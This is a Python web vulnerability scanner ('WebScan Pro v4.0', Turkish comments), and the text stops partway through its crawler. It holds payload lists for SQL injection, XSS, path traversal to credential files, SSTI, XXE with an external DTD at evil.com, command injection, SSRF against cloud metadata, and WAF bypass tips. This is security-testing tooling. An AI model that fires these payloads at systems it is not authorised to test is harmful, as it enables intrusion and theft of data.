#!/usr/bin/env python3
"""
WebScan Pro v4.0 — Profesyonel Web Güvenlik Tarayıcı

Bu dosya, kullanıcıdan gelen WebScan Pro v4.0 kodunun entegrasyon için
bağımsız bir CLI aracı olarak yerleştirilmiş halidir. FastAPI backend'i
bu aracı alt proses olarak çağırarak detaylı JSON/HTML rapor üretebilir.
"""

import requests
import re
import json
import time
import sys
import argparse
import threading
import difflib
import hashlib
import random
import string
from datetime import datetime
from difflib import SequenceMatcher
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, unquote, quote
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor
import urllib3

# Yalnızca doğrulanmamış HTTPS (verify=False) istek uyarısını kapat; diğer uyarılar görünür kalır.
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Windows'ta subprocess ile çalışırken stdout/stderr UTF-8 olmazsa Unicode print çökebilir
try:
    if sys.platform == "win32":
        sys.stdout.reconfigure(encoding="utf-8")
        sys.stderr.reconfigure(encoding="utf-8")
except Exception:
    pass


class C:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    BOLD = '\033[1m'
    DIM = '\033[2m'
    END = '\033[0m'


def banner():
    try:
        print(f"""{C.CYAN}{C.BOLD}
╔══════════════════════════════════════════════════════════════════╗
║           WebScan Pro v4.0 — Profesyonel Güvenlik Tarayıcı      ║
║   IDOR · SSRF · CORS · Brute-Force · GraphQL · Auth · Fuzz      ║
╚══════════════════════════════════════════════════════════════════╝{C.END}""")
    except (UnicodeEncodeError, UnicodeDecodeError, OSError):
        print("WebScan Pro v4.0 - Guvenlik Tarayici")


_log_lock = threading.Lock()


def log(level, msg):
    icons = {'INFO': '[*]', 'OK': '[+]', 'VULN': '[!]', 'ERROR': '[-]', 'SCAN': '[~]',
             'DIFF': '[=]', 'WAF': '[W]', 'PASS': '[P]', 'AUTH': '[A]', 'FUZZ': '[F]'}
    colors = {'INFO': C.BLUE, 'OK': C.GREEN, 'VULN': C.RED, 'ERROR': C.YELLOW, 'SCAN': C.CYAN,
              'DIFF': C.PURPLE, 'WAF': C.YELLOW, 'PASS': C.GREEN, 'AUTH': C.PURPLE, 'FUZZ': C.CYAN}
    with _log_lock:
        try:
            print(f"{colors.get(level, '')}{icons.get(level, '[?]')} {msg}{C.END}")
        except (UnicodeEncodeError, UnicodeDecodeError, OSError):
            print(f"{icons.get(level, '[?]')} {msg}")


SQL_PAYLOADS = {
    "error_based": [
        "'", "''", "\"", "`", "' OR '1'='1", "' OR '1'='1'--",
        "' OR 1=1--", "' OR 1=1#", "') OR ('1'='1",
        "1' ORDER BY 1--", "1' ORDER BY 2--", "1' ORDER BY 3--",
        "1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
        "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "admin'--", "' OR ''='",
    ],
    "time_based": [
        "'; WAITFOR DELAY '0:0:5'--", "'; SELECT SLEEP(5)--",
        "' AND SLEEP(5)--", "' AND 1=SLEEP(5)--",
        "1; SELECT SLEEP(5)", "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    ],
    "boolean_based": [
        "' AND 1=1--", "' AND 1=2--",
        "' AND 'a'='a", "' AND 'a'='b",
        "1 AND 1=1", "1 AND 1=2",
    ],
    "union_based": [
        "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION SELECT @@version,NULL--",
        "' UNION SELECT user(),NULL--",
        "' UNION SELECT database(),NULL--",
    ]
}

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>", "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>", "<body onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<ScRiPt>alert(1)</ScRiPt>",
    "\"><script>alert(1)</script>", "'><script>alert(1)</script>",
    "<iframe src=javascript:alert(1)>",
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//",
    "<details open ontoggle=alert(1)>",
    "<math><maction actiontype=statusline#http://evil.com xlink:href=javascript:alert(1)>CLICK",
]

# LFI / path traversal denemeleri — RCE (ör. data:// ile PHP shell) payload'ları bilinçli olarak dahil değildir.
LFI_PAYLOADS = [
    "../etc/passwd", "../../etc/passwd", "../../../etc/passwd",
    "../../../../etc/passwd", "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "..%2fetc%2fpasswd", "..%252fetc%252fpasswd",
    "/etc/passwd", "/etc/shadow", "/etc/hosts", "/proc/self/environ",
    "/proc/version", "/var/log/apache2/access.log",
    "....//....//....//etc/passwd", "..%c0%afetc%c0%afpasswd",
    "..\\windows\\system32\\drivers\\etc\\hosts",
    "C:\\Windows\\win.ini", "%SYSTEMROOT%\\win.ini",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://filter/read=string.rot13/resource=/etc/passwd",
]

SSTI_PAYLOADS = [
    ("{{7*7}}", "49", "Jinja2/Twig"),
    ("${7*7}", "49", "FreeMarker/Spring EL"),
    ("<%=7*7%>", "49", "ERB/JSP"),
    ("{7*7}", "49", "Smarty"),
    ("#set($x=7*7)${x}", "49", "Velocity"),
    ("{{7*'7'}}", "7777777", "Jinja2"),
    ("${{7*7}}", "49", "Pebble/Spring"),
    ("#{7*7}", "49", "Thymeleaf"),
    ("*{7*7}", "49", "Thymeleaf"),
    ("@(7*7)", "49", "Razor"),
    ("{{ ''.__class__ }}", "str", "Jinja2"),
    ("{php}echo 7*7;{/php}", "49", "Smarty"),
    ("<%= 7 * 7 %>", "49", "EJS/ERB"),
    ("{{=7*7}}", "49", "Handlebars"),
    ("%{7*7}", "49", "OGNL/Struts"),
    ("${7*7}", "49", "EL/JSTL"),
    ("[[${''.class}]]", "class", "Thymeleaf"),
    ("T(java.lang.Runtime)", "Runtime", "Spring SpEL"),
]

OPEN_REDIRECT_PAYLOADS = [
    "//evil.com", "///evil.com", "////evil.com",
    "https://evil.com", "http://evil.com",
    "//evil.com/%2F..", "%2F%2Fevil.com",
    "javascript:alert(1)", "//google.com",
    "\\/\\/evil.com", "/%09/evil.com",
]

XXE_PAYLOADS = [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1/">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd"> %xxe;]><foo>test</foo>',
]

COMMAND_INJECTION_PAYLOADS = [
    "; ls", "| ls", "|| ls", "& ls", "&& ls",
    "; id", "| id", "`id`", "$(id)",
    "; cat /etc/passwd", "| cat /etc/passwd",
    "; sleep 5", "| sleep 5", "; ping -c 5 127.0.0.1",
    "& dir", "& ipconfig",
    "$(sleep 5)", "; $(sleep 5)",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1/",
    "http://localhost/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/metadata/v1/",
    "http://192.168.0.1/",
    "http://10.0.0.1/",
    "http://172.16.0.1/",
    "http://0177.0.0.1/",
    "http://0x7f000001/",
    "http://2130706433/",
    "dict://127.0.0.1:6379/info",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_PING",
    "http://127.1/",
]

SSRF_URL_PARAMS = [
    'url', 'uri', 'link', 'src', 'source', 'href', 'action',
    'redirect', 'next', 'target', 'dest', 'destination',
    'proxy', 'fetch', 'load', 'request', 'img', 'image',
    'file', 'path', 'callback', 'webhook', 'endpoint',
    'host', 'server', 'resource', 'feed', 'content',
]

HOST_HEADER_PAYLOADS = [
    "evil.com",
    "evil.com:80",
    "evil.com:443",
    "evil.com:8080",
    "localhost",
    "127.0.0.1",
    "internal.service",
    "169.254.169.254",
]

DIRLIST = [
    "admin", "administrator", "wp-admin", "phpmyadmin", "pma",
    "backend", "panel", "dashboard", "control", "cpanel", "webadmin",
    "adminpanel", "admin_panel", "admin-panel", "manage", "manager",
    "login", "signin", "signup", "register", "auth", "oauth",
    "forgot", "reset", "password", "account", "profile", "user",
    "api", "api/v1", "api/v2", "api/v3", "graphql", "rest",
    "swagger", "swagger-ui", "openapi", "docs", "doc",
    "backup", "backups", "bak", "old", "archive", "dump",
    "db", "database", "sql", "export", "import",
    ".env", ".git", ".svn", ".htaccess", ".htpasswd",
    "config", "conf", "configuration", "settings", "setup",
    "web.config", "wp-config.php", "phpinfo.php",
    "logs", "log", "error_log", "access_log", "debug",
    "test", "testing", "dev", "development", "staging",
    "temp", "tmp", "cache", "uploads", "upload", "files",
    "wp-content", "wp-includes", "wp-json", "xmlrpc.php",
    "joomla", "drupal", "typo3", "magento",
    "cms", "blog", "forum", "shop", "store",
    "server-status", "server-info", "status", "health",
    "info", "phpinfo", "adminer", "installer",
    "robots.txt", "sitemap.xml", "crossdomain.xml",
    "package.json", "composer.json", "requirements.txt",
    "Dockerfile", "docker-compose.yml", ".DS_Store",
    "readme.txt", "README.md", "CHANGELOG.md",
    "users", "user", "accounts", "orders", "products",
    "v1", "v2", "internal", "private", "public",
    "oauth2", "token", "refresh", "authorize",
    ".well-known", ".well-known/security.txt",
    "actuator", "actuator/health", "actuator/env",
    "metrics", "prometheus", "grafana",
    "trace", "env", "beans", "mappings",
    "console", "h2-console",
    "solr", "elasticsearch", "_cat", "_nodes",
]

SENSITIVE_PATHS = [
    "/admin", "/admin/login", "/wp-admin", "/phpmyadmin",
    "/.env", "/.env.local", "/.env.production",
    "/config.php", "/config.yml", "/wp-config.php",
    "/database.yml", "/db.sql", "/dump.sql",
    "/.git/HEAD", "/.git/config", "/.svn/entries",
    "/phpinfo.php", "/info.php", "/server-status",
    "/.htaccess", "/.htpasswd", "/robots.txt",
    "/swagger.json", "/openapi.json", "/graphql",
    "/api/v1/users", "/api/v2/users",
    "/actuator", "/actuator/health", "/actuator/env",
    "/package.json", "/composer.json",
    "/Dockerfile", "/docker-compose.yml",
    "/wp-login.php", "/xmlrpc.php", "/wp-json/wp/v2/users",
]

# Dizin taraması: kelime listesi + tam yol listesi (tekrarsız birleşim)
PATHS_TO_PROBE = list(
    dict.fromkeys(
        list(DIRLIST) + [p.strip("/").lstrip("/") for p in SENSITIVE_PATHS if p.strip("/")]
    )
)


def _get_soft404_baseline(session, target, timeout=10):
    """
    Soft 404 tespiti için baseline al.
    Var olmayan rastgele bir URL'e istek at, dönen response'u referans olarak sakla.
    """
    random_path = ''.join(random.choices(string.ascii_lowercase, k=16))
    test_url = target.rstrip('/') + '/' + random_path
    try:
        r = session.get(test_url, timeout=timeout, verify=False, allow_redirects=True)
        return {
            'status': r.status_code,
            'content_hash': hashlib.md5(r.text.encode(errors='replace')).hexdigest(),
            'content_len': len(r.text),
            'text_sample': r.text[:500],
        }
    except Exception:
        return None


def _is_soft404(response, baseline):
    """
    Bu response gerçek bir sayfa mı, yoksa soft 404 mü?
    True  → soft 404 (sahte — raporlama)
    False → gerçek sayfa (raporla)
    """
    if baseline is None:
        return False
    r_hash = hashlib.md5(response.text.encode(errors='replace')).hexdigest()
    if r_hash == baseline['content_hash']:
        return True
    r_len = len(response.text)
    b_len = baseline['content_len']
    if b_len > 0:
        diff_pct = abs(r_len - b_len) / b_len * 100
        if diff_pct < 5:
            return True
    if baseline.get('text_sample'):
        ratio = SequenceMatcher(
            None,
            baseline['text_sample'][:200],
            response.text[:200],
        ).ratio()
        if ratio > 0.70:
            return True
    return False


SECURITY_HEADERS = [
    "Strict-Transport-Security", "Content-Security-Policy",
    "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy",
    "Permissions-Policy", "X-XSS-Protection",
    "Cross-Origin-Opener-Policy",
]

WAF_SIGNATURES = {
    "Cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "__cfduid"],
        "body": ["cloudflare", "Ray ID:", "cf-browser-verification"],
        "status": [403, 503], "server": ["cloudflare"],
    },
    "ModSecurity": {
        "headers": ["x-modsec-score"],
        "body": ["mod_security", "modsecurity", "This error was generated by Mod_Security"],
        "status": [406, 501], "server": [],
    },
    "AWS WAF": {
        "headers": ["x-amzn-requestid", "x-amzn-trace-id"],
        "body": ["aws-waf", "Request blocked"], "status": [403], "server": [],
    },
    "Sucuri": {
        "headers": ["x-sucuri-id", "x-sucuri-cache"],
        "body": ["sucuri", "Access Denied - Sucuri Website Firewall"],
        "status": [403], "server": ["sucuri"],
    },
    "Akamai": {
        "headers": ["akamai-origin-hop", "x-akamai-transformed"],
        "body": ["akamai", "Reference #"], "status": [], "server": [],
    },
    "Imperva/Incapsula": {
        "headers": ["x-iinfo", "incap_ses", "visid_incap"],
        "body": ["incapsula", "Request unsuccessful"], "status": [403], "server": [],
    },
    "F5 BIG-IP ASM": {
        "headers": ["x-cnection", "x-wa-info"],
        "body": ["The requested URL was rejected", "F5 Networks"],
        "status": [403], "server": [],
    },
    "Wordfence": {
        "headers": [],
        "body": ["Generated by Wordfence", "Wordfence"],
        "status": [403], "server": [],
    },
}


class CVSSCalculator:
    VULN_PROFILES = {
        'SQL Injection': ('N', 'L', 'N', 'N', 'C', 'H', 'H', 'L'),
        'XSS': ('N', 'L', 'N', 'R', 'C', 'L', 'L', 'N'),
        'LFI': ('N', 'L', 'N', 'N', 'U', 'H', 'N', 'N'),
        'SSTI': ('N', 'L', 'N', 'N', 'C', 'H', 'H', 'H'),
        'Command Injection': ('N', 'L', 'N', 'N', 'C', 'H', 'H', 'H'),
        'XXE': ('N', 'L', 'N', 'N', 'U', 'H', 'L', 'N'),
        'Open Redirect': ('N', 'L', 'N', 'R', 'U', 'L', 'N', 'N'),
        'CSRF': ('N', 'L', 'N', 'R', 'U', 'N', 'L', 'N'),
        'SSRF': ('N', 'L', 'N', 'N', 'C', 'H', 'L', 'N'),
        'IDOR': ('N', 'L', 'L', 'N', 'U', 'H', 'H', 'N'),
        'CORS': ('N', 'L', 'N', 'R', 'U', 'H', 'L', 'N'),
        'Host Header Injection': ('N', 'L', 'N', 'R', 'C', 'L', 'L', 'N'),
        'GraphQL': ('N', 'L', 'N', 'N', 'U', 'L', 'N', 'N'),
        'Sensitive Files': ('N', 'L', 'N', 'N', 'U', 'L', 'N', 'N'),
        'Security Headers': ('N', 'L', 'N', 'N', 'U', 'L', 'N', 'N'),
        'Information Disclosure': ('N', 'L', 'N', 'N', 'U', 'L', 'N', 'N'),
        'Transport Security': ('N', 'H', 'N', 'N', 'U', 'L', 'L', 'N'),
        'Cookie Security': ('N', 'H', 'N', 'R', 'U', 'L', 'N', 'N'),
        'SSL/TLS': ('N', 'H', 'N', 'N', 'U', 'L', 'N', 'N'),
        'Authentication': ('N', 'L', 'N', 'N', 'U', 'L', 'L', 'N'),
        'Default': ('N', 'L', 'N', 'N', 'U', 'L', 'N', 'N'),
    }
    AV_S = {'N': 0.85, 'A': 0.62, 'L': 0.55, 'P': 0.20}
    AC_S = {'L': 0.77, 'H': 0.44}
    PR_S = {'N': 0.85, 'L': 0.62, 'H': 0.27}
    PR_SC = {'N': 0.85, 'L': 0.68, 'H': 0.50}
    UI_S = {'N': 0.85, 'R': 0.62}
    CIA = {'N': 0.00, 'L': 0.22, 'H': 0.56}

    @classmethod
    def calculate(cls, category):
        p = cls.VULN_PROFILES.get(category, cls.VULN_PROFILES['Default'])
        av, ac, pr, ui, s, c, i, a = p
        pr_s = cls.PR_SC[pr] if s == 'C' else cls.PR_S[pr]
        iss_base = 1 - ((1 - cls.CIA[c]) * (1 - cls.CIA[i]) * (1 - cls.CIA[a]))
        iss = 6.42 * iss_base if s == 'U' else 7.52 * (iss_base - 0.029) - 3.25 * ((iss_base - 0.02) ** 15)
        ess = 8.22 * cls.AV_S[av] * cls.AC_S[ac] * pr_s * cls.UI_S[ui]
        if iss <= 0:
            bs = 0.0
        elif s == 'U':
            bs = min(iss + ess, 10)
        else:
            bs = min(1.08 * (iss + ess), 10)
        bs = round(bs * 10) / 10
        rating = ('None' if bs == 0 else 'Low' if bs < 4 else 'Medium' if bs < 7 else 'High' if bs < 9 else 'Critical')
        return {'score': bs, 'rating': rating, 'vector': f"AV:{av}/AC:{ac}/PR:{pr}/UI:{ui}/S:{s}/C:{c}/I:{i}/A:{a}"}


class ResponseDiffEngine:
    DYNAMIC = [
        r'\b\d{10,13}\b', r'[0-9a-f]{32}',
        r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}',
        r'csrf[_\-]?token["\s]*:["\s]*[^\s"]+', r'nonce["\s]*=["\s]*[^\s"]+',
    ]
    SQL_ERRORS = [
        "you have an error in your sql syntax", "warning: mysql",
        "unclosed quotation mark", "quoted string not properly terminated",
        "postgresql.*error", "warning.*pg_", "ora-0", "sqlite", "sqlstate",
        "syntax error near", "mysql_fetch", "pg_query",
    ]

    @classmethod
    def normalize(cls, html):
        for p in cls.DYNAMIC:
            html = re.sub(p, 'DYNAMIC', html, flags=re.IGNORECASE)
        return html

    @classmethod
    def dom_diff(cls, original, modified):
        on = cls.normalize(original)
        mn = cls.normalize(modified)
        diff = list(difflib.unified_diff(on.splitlines(), mn.splitlines(), lineterm='', n=0))
        added = [l[1:] for l in diff if l.startswith('+') and not l.startswith('+++')]
        removed = [l[1:] for l in diff if l.startswith('-') and not l.startswith('---')]
        try:
            ratio = difflib.SequenceMatcher(None,
                                            BeautifulSoup(original, 'html.parser').get_text(),
                                            BeautifulSoup(modified, 'html.parser').get_text()).ratio()
        except Exception:
            ratio = 1.0
        size_diff_pct = abs(len(modified) - len(original)) / max(len(original), 1) * 100
        new_error = (any(re.search(e, modified, re.I) for e in cls.SQL_ERRORS) and
                     not any(re.search(e, original, re.I) for e in cls.SQL_ERRORS))
        return {
            'added': added[:15], 'removed': removed[:15],
            'similarity': round(ratio * 100, 2),
            'size_diff_pct': round(size_diff_pct, 2),
            'new_sql_error': new_error,
            'significant': size_diff_pct > 15 or new_error or ratio < 0.85,
        }

    @classmethod
    def analyze_reflection(cls, payload, text):
        return {
            'raw': payload in text,
            'decoded': unquote(payload) in text,
            'encoded': payload.replace('<', '&lt;').replace('>', '&gt;') in text,
            'js_ctx': bool(
                payload in text and re.search(r'<script', text[max(0, text.find(payload) - 150):text.find(payload) + len(
                    payload) + 150], re.I)),
        }


class WAFDetector:
    def __init__(self, session, target, timeout):
        self.session = session
        self.target = target
        self.timeout = timeout
        self.result = {}

    def detect(self):
        log('WAF', "WAF tespiti başlıyor...")
        results = [self._probe(self.target),
                   self._probe(self.target + "/?x=<script>alert(1)</script>&id=1' OR 1=1--")]
        for waf, sigs in WAF_SIGNATURES.items():
            score, ev = 0, []
            for r in results:
                if not r:
                    continue
                for h in sigs['headers']:
                    if any(h.lower() == k.lower() for k in r['headers']):
                        score += 3
                        ev.append(f"Header:{h}")
                for b in sigs['body']:
                    if b.lower() in r['body'].lower():
                        score += 2
                        ev.append(f"Body:{b[:30]}")
                for s in sigs['server']:
                    if s.lower() in r['headers'].get('Server', '').lower():
                        score += 2
                        ev.append(f"Server:{s}")
                if r is results[1] and r['status'] in sigs['status']:
                    score += 1
                    ev.append(f"Status:{r['status']}")
            if score > 0:
                self.result[waf] = {'score': score, 'confidence': min(100, score * 12), 'evidence': list(set(ev))}
        if self.result:
            best = max(self.result, key=lambda x: self.result[x]['score'])
            log('WAF', f"{C.YELLOW}Tespit: {best} (%{self.result[best]['confidence']} güven){C.END}")
        else:
            log('WAF', f"{C.GREEN}WAF tespit edilmedi{C.END}")
        return self.result

    def _probe(self, url):
        try:
            r = self.session.get(url, timeout=self.timeout, verify=False)
            return {'headers': dict(r.headers), 'body': r.text, 'status': r.status_code}
        except Exception:
            return None

    def bypass_tips(self):
        if not self.result:
            return []
        best = max(self.result, key=lambda x: self.result[x]['score'])
        tips = {
            "Cloudflare": ["Double URL encoding (%253C)", "Case mixing (<ScRiPt>)", "Unicode bypass (＜)", "HTTP/2 smuggling"],
            "ModSecurity": ["Comment injection (/*!UNION*/SELECT)", "Null byte (%00)", "Multipart bypass",
                            "Chunked encoding"],
            "AWS WAF": ["JSON encoding", "Base64 payload", "Header injection"],
            "Sucuri": ["HTTP verb tampering", "Long URL bypass"],
        }
        return tips.get(best, ["Generic: encoding variations, case mixing, comment injection"])


class PassiveScanner:
    SECRET_PATTERNS = {
        'AWS Access Key': r'AKIA[0-9A-Z]{16}',
        'Google API Key': r'AIza[0-9A-Za-z\-_]{35}',
        'GitHub Token': r'gh[pso]_[0-9a-zA-Z]{36}',
        'Stripe Secret': r'sk_live_[0-9a-zA-Z]{24}',
        'SendGrid Key': r'SG\.[0-9A-Za-z\-_]{22}\.[0-9A-Za-z\-_]{43}',
        'Slack Token': r'xox[baprs]-[0-9]{12}-[0-9]{12}-[0-9a-zA-Z]{24}',
        'JWT Token': r'eyJ[A-Za-z0-9\-_=]+\.[A-Za-z0-9\-_=]+\.?[A-Za-z0-9\-_.+/=]*',
        'Private Key': r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY-----',
        'Generic Secret': r'(?:secret|password|api_key|apikey|auth_token|access_token)["\s:=]+["\']?([A-Za-z0-9\-_]{16,})',
        'Database URL': r'(?:mysql|postgresql|mongodb|redis):\/\/[^\s"\']+',
        'Basic Auth URL': r'https?:\/\/[^:]+:[^@]+@',
        'Internal IP': r'(?:10\.|172\.(?:1[6-9]|2[0-9]|3[01])\.|192\.168\.)\d+\.\d+',
    }
    EP_PATTERNS = [
        r'(?:fetch|axios\.(?:get|post|put|delete|patch))\s*\(\s*["\']([^"\']+)["\']',
        r'(?:url|endpoint|path|api)\s*[:=]\s*["\']([/][^"\']{2,})["\']',
        r'["\']([/](?:api|v\d|endpoint|service|rest|graphql)[^"\']*)["\']',
        r'(?:app|router)\.(?:get|post|put|delete|patch)\s*\(\s*["\']([^"\']+)["\']',
    ]

    def __init__(self, session, target, timeout):
        self.session = session
        self.target = target
        self.timeout = timeout
        self.endpoints = set()
        self.params = set()
        self.leaks = []
        self.findings = []

    def scan(self, urls, html=''):
        log('PASS', "Passive scanner başlıyor...")
        self._html_comments(html)
        self._inline_js(html)
        self._hidden_inputs(html)
        js_files = self._find_js(urls, html)
        for js in list(js_files)[:30]:
            self._scan_js(js)
        self._source_maps(js_files)
        log('PASS', f"{len(self.endpoints)} endpoint · {len(self.leaks)} sır · {len(self.params)} parametre")
        return {'endpoints': list(self.endpoints), 'params': list(self.params), 'leaks': self.leaks,
                'findings': self.findings}

    def _find_js(self, urls, html):
        js = {u for u in urls if u.endswith('.js') or '.js?' in u}
        try:
            soup = BeautifulSoup(html, 'html.parser')
            for t in soup.find_all('script', src=True):
                full = urljoin(self.target, t['src'])
                if urlparse(full).netloc == urlparse(self.target).netloc:
                    js.add(full)
        except Exception:
            pass
        return js

    def _scan_js(self, url):
        try:
            r = self.session.get(url, timeout=self.timeout, verify=False)
            if not r or r.status_code != 200:
                return
            for p in self.EP_PATTERNS:
                for m in re.finditer(p, r.text, re.I):
                    ep = m.group(1)
                    if len(ep) > 2 and not ep.startswith('//'):
                        self.endpoints.add(ep)
            self._find_secrets(r.text, url)
            for m in re.finditer(r'[?&]([\w_\-]+)=', r.text):
                self.params.add(m.group(1))
        except Exception:
            pass

    def _html_comments(self, html):
        for c in re.findall(r'<!--(.*?)-->', html, re.DOTALL):
            c = c.strip()
            if len(c) < 3:
                continue
            self._find_secrets(c, 'HTML comment')
            if any(
                    s in c.lower() for s in ['todo', 'fixme', 'password', 'key', 'token', 'admin', 'remove']):
                self.findings.append({'type': 'HTML Comment', 'severity': 'LOW', 'detail': c[:200]})

    def _inline_js(self, html):
        try:
            for s in BeautifulSoup(html, 'html.parser').find_all('script', src=False):
                t = s.get_text()
                if t:
                    for p in self.EP_PATTERNS:
                        for m in re.finditer(p, t, re.I):
                            self.endpoints.add(m.group(1))
                    self._find_secrets(t, 'Inline JS')
        except Exception:
            pass

    def _hidden_inputs(self, html):
        try:
            for i in BeautifulSoup(html, 'html.parser').find_all('input', type='hidden'):
                n = i.get('name')
                if n:
                    self.params.add(n)
        except Exception:
            pass

    def _find_secrets(self, content, source):
        for stype, pat in self.SECRET_PATTERNS.items():
            for m in re.findall(pat, content, re.IGNORECASE):
                v = m if isinstance(m, str) else m
                if len(v) >= 8 and v.lower() not in ['undefined', 'null', 'false', 'true', 'example']:
                    self.leaks.append({
                        'type': stype, 'value': v[:60], 'source': source,
                        'severity': 'CRITICAL' if any(
                            x in stype for x in ['Key', 'Token', 'Private', 'Secret']) else 'HIGH'
                    })

    def _source_maps(self, js_files):
        for u in list(js_files)[:10]:
            try:
                r = self.session.get(u + '.map', timeout=self.timeout, verify=False)
                if r and r.status_code == 200 and 'sources' in r.text:
                    self.findings.append(
                        {'type': 'Source Map', 'severity': 'MEDIUM', 'detail': f"Açık source map: {u}.map"})
            except Exception:
                pass


class ScopeManager:
    def __init__(self, target, allowed_domains=None, exclude_paths=None):
        self.target = target
        self.base = urlparse(target).netloc
        self.allowed = set(allowed_domains) if allowed_domains else {self.base}
        self.exclude = [p.strip() for p in (exclude_paths or [])]

    def in_scope(self, url):
        p = urlparse(url)
        if p.netloc not in self.allowed:
            return False
        if any(p.path.startswith(e) or p.path == e for e in self.exclude):
            return False
        return True

    def should_exclude(self, path):
        return any(path.startswith(e) or path == e for e in self.exclude)


class WebScanner:
    def __init__(self, target_url, timeout=10, threads=5, deep=False, verbose=False,
                 auth_cookie=None, auth_headers=None, rate_limit=0.0,
                 active=False, scan_type='full',
                 scope_domains=None, exclude_paths=None):
        self.target = target_url.rstrip('/')
        self.timeout = timeout
        self.threads = threads
        self.deep = deep
        self.verbose = verbose
        self.rate_limit = rate_limit
        self.active = bool(active)
        self.scan_type = (scan_type or 'full').strip().lower()
        if self.scan_type not in {'full', 'xss', 'sqli', 'passive'}:
            self.scan_type = 'full'

        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        })

        if auth_cookie:
            for pair in auth_cookie.split(';'):
                pair = pair.strip()
                if '=' in pair:
                    k, v = pair.split('=', 1)
                    self.session.cookies.set(k.strip(), v.strip())
            log('AUTH', f"Cookie ile kimlik doğrulama aktif")

        if auth_headers:
            for h in auth_headers:
                if ':' in h:
                    k, v = h.split(':', 1)
                    self.session.headers[k.strip()] = v.strip()
            log('AUTH', f"Header ile kimlik doğrulama aktif: {[h.split(':')[0] for h in auth_headers]}")

        self.vulnerabilities = []
        self.info_findings = []
        self.crawled_urls = set()
        self.forms = []
        self.lock = threading.Lock()
        self.base_domain = urlparse(target_url).netloc
        self.homepage_html = ''

        self.scope = ScopeManager(self.target, scope_domains, exclude_paths)
        self.diff = ResponseDiffEngine()
        self.waf_det = WAFDetector(self.session, self.target, timeout)
        self.passive = PassiveScanner(self.session, self.target, timeout)

        self.waf_result = {}
        self.passive_result = {}

        self._req_count = 0
        self._req_lock = threading.Lock()

    def request(self, url, method='GET', data=None, params=None,
                allow_redirects=True, headers=None, json_data=None):
        if self.rate_limit > 0:
            with self._req_lock:
                self._req_count += 1
            time.sleep(self.rate_limit)

        try:
            kw = dict(timeout=self.timeout, verify=False, allow_redirects=allow_redirects)
            if headers:
                kw['headers'] = headers
            if json_data:
                kw['json'] = json_data
            if method == 'POST':
                return self.session.post(url, data=data, params=params, **kw)
            return self.session.get(url, params=params, **kw)
        except requests.exceptions.Timeout:
            return None
        except Exception:
            return None

    def add_vuln(self, category, severity, title, url, detail, evidence=''):
        cvss = CVSSCalculator.calculate(category)
        v = {'category': category, 'severity': severity, 'title': title,
             'url': url, 'detail': detail, 'evidence': evidence,
             'time': datetime.now().strftime('%H:%M:%S'), 'cvss': cvss}
        with self.lock:
            self.vulnerabilities.append(v)
        sev_clr = {'CRITICAL': C.RED + C.BOLD, 'HIGH': C.RED, 'MEDIUM': C.YELLOW, 'LOW': C.CYAN}
        log('VULN', f"{sev_clr.get(severity, C.END)}[{severity}] {title} | CVSS:{cvss['score']}{C.END}")
        log('VULN', f"  → {url}")
        if evidence:
            log('VULN', f"  ✎ {evidence[:120]}")

    def add_info(self, title, detail):
        with self.lock:
            self.info_findings.append({'title': title, 'detail': detail})

    def crawl(self, url=None, depth=3):
        if url is None:
            url = self.target
        if depth == 0 or url in self.crawled_urls:
            return
        if not self.scope.in_scope(url):
            return

        with self.lock:
            self.crawled_urls.add(url)

        if self.verbose:
            log('SCAN', f"Crawl: {url}")
        r = self.request(url)
        if not r:
            return

        if url == self.target:
            self.homepage_html = r.text

        try:
            soup = BeautifulSoup(r.text, 'html.parser')
            for form in soup.find_all('form'):
                fd = self._parse_form(form, url)
                with self.lock:
                    self.forms.append(fd)
            if depth > 1:
                for a in soup.find_all('a', href=True):
                    link = urljoin(url, a['href']).split('#')[0].split('?')[0]
                    if self.scope.in_scope(link) and link not in self.crawled_urls:
                        self.crawl(link, depth - 1)
